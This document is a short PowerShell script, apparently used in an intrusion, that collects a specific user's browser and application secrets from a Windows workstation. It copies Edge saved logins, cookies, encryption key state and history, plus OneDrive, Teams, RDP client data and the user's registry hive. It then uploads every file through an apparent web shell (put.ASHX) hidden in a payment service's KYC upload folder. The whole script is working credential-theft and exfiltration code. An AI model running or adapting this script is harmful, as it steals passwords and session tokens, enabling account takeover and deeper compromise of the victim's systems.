$ErrorActionPreference='Continue'
$W='ws07'; $U='l.mansour'; $R="C:\Users\$U"; $P='C:\Temp\push3'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$pairs=@()
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Local State","edge/Local State")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Login Data","edge/Login Data")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Network\Cookies","edge/Cookies")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Preferences","edge/Preferences")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Web Data","edge/Web Data")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\History","edge/History")
$pairs += ,@("$R\AppData\Local\Microsoft\OneDrive\settings","onedrive/settings")
$pairs += ,@("$R\AppData\Local\Microsoft\Teams","teams/local")
$pairs += ,@("$R\AppData\Roaming\Microsoft\Teams","teams/roam")
$pairs += ,@("$R\AppData\Local\Microsoft\Terminal Server Client","rdp")
$pairs += ,@("$R\NTUSER.DAT","NTUSER.DAT")
foreach($pr in $pairs){
  $src=$pr[0]; $tag=$pr[1]
  if(!(Test-Path -LiteralPath $src)){ continue }
  $files=@()
  if((Get-Item -LiteralPath $src -Force) -is [System.IO.DirectoryInfo]){ $files=Get-ChildItem -LiteralPath $src -Recurse -File -Force -EA 0 } else { $files=@(Get-Item -LiteralPath $src -Force) }
  foreach($f in $files){
    $rel=($f.FullName.Substring($R.Length+1)) -replace '\\','__' -replace ' ','_'
    $n="i237_$W" + '__' + $rel
    if($n.Length -gt 180){ $n=$n.Substring(0,180) }
    $t=Join-Path $P $n
    $ok=$false
    try { [IO.File]::WriteAllBytes($t,[IO.File]::ReadAllBytes($f.FullName)); $ok=$true } catch { try { & cmd.exe /c "copy /b /y `"$($f.FullName)`" `"$t`"" 2>&1 | Out-Null; if((Get-Item $t -EA 0).Length -gt 0){$ok=$true} } catch {} }
    if($ok){ try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n,$t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR $($_.Exception.Message) $n" } } else { "COPYFAIL $rel" }
  }
}
"=== END"
